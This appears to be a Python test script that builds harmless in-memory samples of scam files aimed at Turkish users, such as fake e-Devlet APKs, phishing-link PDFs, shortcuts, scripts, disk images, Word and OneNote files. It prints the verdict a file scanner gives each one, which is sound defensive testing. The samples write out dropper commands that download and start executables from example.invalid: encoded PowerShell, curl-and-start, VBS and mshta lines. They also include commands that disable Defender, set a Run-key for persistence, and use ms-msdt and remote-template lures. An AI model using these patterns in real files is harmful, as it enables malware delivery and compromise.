"""Check the file scanner on harmless copies of common scam files.

Builds each sample in memory (a fake e-Devlet app, a cargo app that reads SMS, PDFs
with links, a web page) and prints the verdict the file scanner gives it. Nothing
harmful is made: the apps hold no code and the links are never opened. The listed
link is Google's own test page, which Web Risk reports as phishing on purpose.
Windows shortcuts, scripts, disk images, Office files and OneNote sections are
written here too; their commands only name example.invalid, a name that can
never exist, and nothing is executed.
Run it in the worker, which holds the Web Risk key:
    dc exec -T worker python scripts/file_samples.py
"""
import io
import logging
import os
import struct
import sys
import zipfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

GOOGLE_TEST_PHISHING = 'http://testsafebrowsing.appspot.com/s/phishing.html'


def axml(package, permissions):
    """A minimal binary AndroidManifest.xml (UTF-16 string pool)."""
    strings = ['manifest', 'package', package, 'uses-permission', 'name'] + permissions
    index = {s: i for i, s in enumerate(strings)}
    body = b''.join(struct.pack('<H', len(s)) + s.encode('utf-16-le') + b'\0\0' for s in strings)
    offsets, at = [], 0
    for s in strings:
        offsets.append(at)
        at += 2 + len(s) * 2 + 2
    body += b'\0' * (-len(body) % 4)
    pool_header = 28 + 4 * len(strings)
    pool = struct.pack('<HHIIIIII', 0x0001, 28, pool_header + len(body), len(strings), 0, 0, pool_header, 0)
    pool += b''.join(struct.pack('<I', o) for o in offsets) + body

    def element(tag, attributes):
        attrs = b''.join(struct.pack('<IIIHBBI', 0xFFFFFFFF, index[n], index[v], 8, 0, 3, index[v]) for n, v in attributes)
        return struct.pack('<HHIIIIIHHHHHH', 0x0102, 16, 36 + len(attrs), 1, 0xFFFFFFFF, 0xFFFFFFFF, index[tag], 20, 20, len(attributes), 0, 0, 0) + attrs

    document = pool + element('manifest', [('package', package)]) + b''.join(element('uses-permission', [('name', p)]) for p in permissions)
    return struct.pack('<HHI', 0x0003, 8, 8 + len(document)) + document


def apk(package, permissions):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, 'w') as archive:
        archive.writestr('AndroidManifest.xml', axml(package, permissions))
        archive.writestr('classes.dex', b'dex\n035\0')
    return stream.getvalue()


def pdf_with_link(url):
    from pypdf import PdfWriter
    from pypdf.annotations import Link
    writer = PdfWriter()
    writer.add_blank_page(200, 200)
    writer.add_annotation(page_number=0, annotation=Link(rect=(10, 10, 100, 50), url=url))
    stream = io.BytesIO()
    writer.write(stream)
    return stream.getvalue()


def zipped(files):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, 'w', zipfile.ZIP_DEFLATED) as archive:
        for name, data in files:
            archive.writestr(name, data)
    return stream.getvalue()


def rar(name, data):
    """A RAR 4 archive holding one stored file."""
    import zlib

    def header(kind, flags, body=b''):
        raw = struct.pack('<BHH', kind, flags, 7 + len(body)) + body
        return struct.pack('<H', zlib.crc32(raw) & 0xffff) + raw
    encoded = name.encode()
    body = struct.pack('<IIBIIBBHI', len(data), len(data), 3, zlib.crc32(data), 0, 20, 0x30, len(encoded), 0) + encoded
    return b'Rar!\x1a\x07\x00' + header(0x73, 0, b'\0' * 6) + header(0x74, 0x8000, body) + data + header(0x7b, 0)


def shortcut(target, arguments='', icon='', show=1):
    """A Windows shortcut (MS-SHLLINK) to target with Unicode string data; it is never run."""
    flags = 0x02 | 0x80 | (0x20 if arguments else 0) | (0x40 if icon else 0)
    header = b'L\0\0\0' + bytes.fromhex('0114020000000000c000000000000046') + struct.pack('<II', flags, 0x20)
    header += b'\0' * 24 + struct.pack('<IIII', 0, 0, show, 0) + b'\0' * 8
    base = target.encode('cp1252') + b'\0'
    volume = struct.pack('<IIII', 16, 3, 0x1234, 0) + b'\0'  # fixed drive, empty label
    info_header = 0x1C
    volume_at, base_at = info_header, info_header + len(volume)
    suffix_at = base_at + len(base)
    body = volume + base + b'\0'
    info = struct.pack('<IIIIIII', info_header + len(body), info_header, 1, volume_at, base_at, 0, suffix_at) + body
    strings = b''.join(struct.pack('<H', len(text)) + text.encode('utf-16-le') for text in (arguments, icon) if text)
    return header + info + strings


def iso(files):
    """A minimal ISO 9660 disk image holding files in its root folder (no Joliet). Nothing in it is run."""
    sector = 2048

    def both16(n):
        return struct.pack('<H', n) + struct.pack('>H', n)

    def both32(n):
        return struct.pack('<I', n) + struct.pack('>I', n)

    def record(name, extent, size, folder=False):
        body = (both32(extent) + both32(size) + bytes([126, 1, 1, 0, 0, 0, 0]) + bytes([2 if folder else 0, 0, 0])
                + both16(1) + bytes([len(name)]) + name)
        raw = bytes([0]) + body
        raw += b'\0' * ((len(raw) + 1) % 2)  # records have an even length, padding included
        return bytes([len(raw) + 1]) + raw

    first_data = 21
    extents, at = [], first_data
    for _, data in files:
        extents.append(at)
        at += max(1, -(-len(data) // sector))
    at = max(at, 32)  # readers look ahead 8 sectors past the descriptors
    root = record(b'\0', 20, sector, True) + record(b'\1', 20, sector, True)
    for (name, data), extent in zip(files, extents):
        root += record(name.upper().encode('ascii') + b';1', extent, len(data))
    root = root.ljust(sector, b'\0')
    path_table_l = bytes([1, 0]) + struct.pack('<IH', 20, 1) + b'\0\0'
    path_table_m = bytes([1, 0]) + struct.pack('>IH', 20, 1) + b'\0\0'
    pvd = (bytes([1]) + b'CD001' + bytes([1, 0]) + b' ' * 32 + b'SAMPLE'.ljust(32) + b'\0' * 8 + both32(at) + b'\0' * 32
           + both16(1) + both16(1) + both16(sector) + both32(len(path_table_l)) + struct.pack('<II', 18, 0)
           + struct.pack('>II', 19, 0) + record(b'\0', 20, sector, True))
    pvd = pvd.ljust(881, b' ') + bytes([1])
    image = b'\0' * (16 * sector) + pvd.ljust(sector, b'\0') + (bytes([255]) + b'CD001' + bytes([1])).ljust(sector, b'\0')
    image += path_table_l.ljust(sector, b'\0') + path_table_m.ljust(sector, b'\0') + root
    for _, data in files:
        image += data.ljust(max(1, -(-len(data) // sector)) * sector, b'\0')
    return image.ljust(at * sector, b'\0')


def script(text, encoding='utf-8'):
    return text.encode(encoding)


def samples():
    """(file name, bytes, expected verdicts)"""
    accessibility = 'android.permission.BIND_ACCESSIBILITY_SERVICE'
    return [
        ('e-Devlet.apk', apk('com.edevlet.giris', [accessibility, 'android.permission.INTERNET']), {'high_risk'}),  # fake package + takeover
        ('Kargo Takip.apk', apk('com.ptt.kargotakip', ['android.permission.RECEIVE_SMS']), {'suspicious'}),
        ('notes.apk', apk('org.example.notes', ['android.permission.INTERNET']), {'not_found', 'unknown'}),
        ('Fatura.pdf', pdf_with_link('https://garanti-bbva-giris.xyz/login'), {'suspicious', 'malicious'}),
        ('Odeme.pdf', pdf_with_link(GOOGLE_TEST_PHISHING), {'malicious'}),
        ('Brosur.pdf', pdf_with_link('https://www.garantibbva.com.tr/'), {'not_found', 'unknown'}),
        ('Kargo.rar', rar('Kargo Takip.apk', apk('com.ptt.kargotakip', ['android.permission.RECEIVE_SMS'])), {'suspicious'}),
        ('Fatura.zip', zipped([('Fatura.pdf.exe', b'MZ' + b'\0' * 64)]), {'suspicious', 'malicious'}),
        ('photos.zip', zipped([('tatil/deniz.jpg', b'\xff\xd8\xff\xe0'), ('tatil/notlar.txt', b'merhaba')]), {'not_found', 'unknown'}),
        ('odeme.html', f'<html><body><a href="{GOOGLE_TEST_PHISHING}">Öde</a></body></html>'.encode(), {'malicious'}),
    ] + shortcut_and_script_samples() + container_samples()


def shortcut_and_script_samples():
    """Shortcuts and scripts written here: the commands only name example.invalid and are never run."""
    import base64
    powershell = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    dropper = 'IEX (New-Object Net.WebClient).DownloadString("http://example.invalid/a.ps1")'
    encoded = base64.b64encode(dropper.encode('utf-16-le')).decode()
    risky, clean = {'suspicious', 'high_risk', 'malicious'}, {'not_found', 'unknown'}
    return [
        ('Fatura.pdf.lnk', shortcut(powershell, '-nop -w hidden -enc ' + encoded, r'C:\Windows\System32\imageres.dll,2'), risky),
        ('Kargo.lnk', shortcut(r'C:\Windows\System32\mshta.exe', ' ' * 260 + 'http://example.invalid/k.hta'), risky),
        ('e-Devlet.lnk', shortcut(r'C:\Windows\System32\cmd.exe', '/c curl -o %TEMP%\\a.exe http://example.invalid/a.exe & start %TEMP%\\a.exe'), risky),
        ('Firefox.lnk', shortcut(r'C:\Program Files\Mozilla Firefox\firefox.exe'), clean),
        ('Belgeler.lnk', shortcut(r'C:\Users\Public\Documents'), clean),
        ('odeme.vbs', script('Set s = CreateObject("WScript.Shell")\r\nSet x = CreateObject("MSXML2.XMLHTTP")\r\n'
                             'x.Open "GET", "http://example.invalid/p.exe", False\r\ns.Run "p.exe", 0, False\r\n'), risky),
        ('fatura.js', script('var a=String.fromCharCode(87,83);var b=String.fromCharCode(99,114);var c=String.fromCharCode(105);'
                             'eval(a+b+c);'), risky),
        ('kur.bat', script('@echo off\r\npowershell -NoProfile -EncodedCommand ' + encoded + '\r\n'), risky),
        ('guncelle.ps1', script('Set-MpPreference -DisableRealtimeMonitoring $true\r\n'
                                'Invoke-WebRequest http://example.invalid/u.exe -OutFile $env:TEMP\\u.exe\r\n', 'utf-16'), risky),
        ('baslat.cmd', script(r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v u /d C:\u.exe /f'), risky),
        ('backup.bat', script('@echo off\r\nxcopy "%USERPROFILE%\\Documents" D:\\Yedek /E /Y\r\necho Tamam\r\n'), clean),
        ('temizle.ps1', script('Get-ChildItem $env:TEMP -Recurse | Remove-Item -Force -ErrorAction SilentlyContinue\r\nWrite-Host "Bitti"', 'utf-16'), clean),
        ('menu.js', script('document.querySelector("#menu").addEventListener("click", function () { this.classList.toggle("open"); });'), clean),
        ('yardim.ps1', script('# Yardım: https://learn.microsoft.com/powershell\r\nGet-Date\r\nGet-Process | Sort-Object CPU | Select-Object -First 5'), clean),
        ('Rapor.docx', docx('Aylık rapor', 'https://www.tcmb.gov.tr/'), clean),
        ('notlar.txt', script('Toplantı notları\r\nYarın 10:00 https://www.example.com/takvim\r\n'), clean),
    ]


def docx(text, link, template=None, field=None):
    """A minimal Word document with one paragraph and one link, without macros.

    template: the address of a remote template; field: a field code added to the text.
    """
    relationships = ('<?xml version="1.0" encoding="UTF-8"?>'
                     '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{}</Relationships>')
    kind = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
    rels = relationships.format(f'<Relationship Id="rId1" Type="{kind}officeDocument" Target="word/document.xml"/>')
    doc_rels = relationships.format(f'<Relationship Id="rId9" Type="{kind}hyperlink" Target="{link}" TargetMode="External"/>')
    types = ('<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
             '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
             '<Default Extension="xml" ContentType="application/xml"/>'
             '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>')
    body = ('<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body><w:p><w:hyperlink r:id="rId9"><w:r><w:t>'
            f'{text}</w:t></w:r></w:hyperlink></w:p>'
            + (f'<w:p><w:r><w:instrText xml:space="preserve"> {field} </w:instrText></w:r></w:p>' if field else '')
            + '</w:body></w:document>')
    parts = [('[Content_Types].xml', types), ('_rels/.rels', rels), ('word/document.xml', body), ('word/_rels/document.xml.rels', doc_rels)]
    if template:
        parts.append(('word/_rels/settings.xml.rels',
                      relationships.format(f'<Relationship Id="rId1" Type="{kind}attachedTemplate" Target="{template}" TargetMode="External"/>')))
    return zipped(parts)


def container_samples():
    """Disk images, Office files that pull things in, OneNote sections and a virtual disk; all harmless."""
    import base64
    risky, clean = {'suspicious', 'high_risk', 'malicious'}, {'not_found', 'unknown'}
    encoded = base64.b64encode('iwr http://example.invalid/a.exe -OutFile a.exe; Start-Process a.exe'.encode('utf-16-le')).decode()
    lure = shortcut(r'C:\Windows\System32\cmd.exe', '/c curl -o %TEMP%\\f.exe http://example.invalid/f.exe & start %TEMP%\\f.exe')
    jpeg = b'\xff\xd8\xff\xe0\x00\x10JFIF\x00' + b'\x00' * 64
    png = b'\x89PNG\r\n\x1a\n' + b'\x00' * 64
    return [
        ('Fatura.iso', iso([('Fatura.pdf.lnk', lure), ('Oku.txt', b'Faturaniz ektedir.')]), risky),
        ('Kargo.img', iso([('Kargo_Takip.exe', b'MZ' + b'\0' * 62)]), risky),
        ('Teklif.docx', docx('Teklif', 'https://www.example.com/', template='http://example.invalid/t.dotm'), risky),
        ('Belge.docx', docx('Belge', 'ms-msdt:/id PCWDiagnostic /skip force /param x'), risky),
        ('Dekont.docx', docx('Dekont', 'https://www.example.com/', field='HYPERLINK "search-ms:query=dekont&amp;crumb=location:\\\\example.invalid\\s"'), risky),
        ('Fatura.one', onenote([('Fatura.hta', f'<html><script>new ActiveXObject("WScript.Shell").Run("powershell -enc {encoded}", 0)</script></html>'.encode())]), risky),
        ('Odeme.one', onenote([('Goruntule.bat', b'@echo off\r\nstart notepad\r\n')]), risky),
        ('Yedek.vhd', b'conectix' + b'\0' * 504, risky),
        ('Tatil.iso', iso([('deniz.jpg', jpeg), ('notlar.txt', b'merhaba')]), clean),
        ('Toplanti.one', onenote([('foto.png', png)], text='Kurulum icin setup.exe calistir'), clean),
    ]


def onenote(files, text=''):
    """A OneNote-style section: the file header and one stored-file object per (name, bytes). Never opened."""
    body = bytes.fromhex('e4525c7b8cd8a74daeb15378d02996d3') + b'\0' * 1008
    body += text.encode('utf-16-le') + b'\0' * 16
    for name, data in files:
        body += name.encode('utf-16-le') + b'\0' * 16
        body += bytes.fromhex('e716e3bd65261145a4c48d4d0b7a9eac') + struct.pack('<QIQ', len(data), 0, 0) + data
        body += bytes.fromhex('22a7fcea95a1724f9f4ec5c3e6dde8d4') + b'\0' * (-len(data) % 8)
    return body


def main():
    logging.disable(logging.ERROR)
    from services.file_deep_analyzer import FileDeepAnalyzer
    analyzer, passed = FileDeepAnalyzer(), 0
    cases = samples()
    for name, content, expected in cases:
        report = analyzer.comprehensive_analysis(content, name)
        links = report.get('link_check') or {}
        ok = report['verdict'] in expected
        passed += ok
        print(f"{'PASS' if ok else 'FAIL'}  {name:<16} {report['verdict']:<11} links={links.get('status', '-')}"
              f" listed={[x['host'] for x in links.get('listed', [])]} look-alike={[x['brand'] for x in links.get('lookalikes', [])]}")
    print(f'\n{passed} of {len(cases)} as expected')
    return 0 if passed == len(cases) else 1


if __name__ == '__main__':
    sys.exit(main())
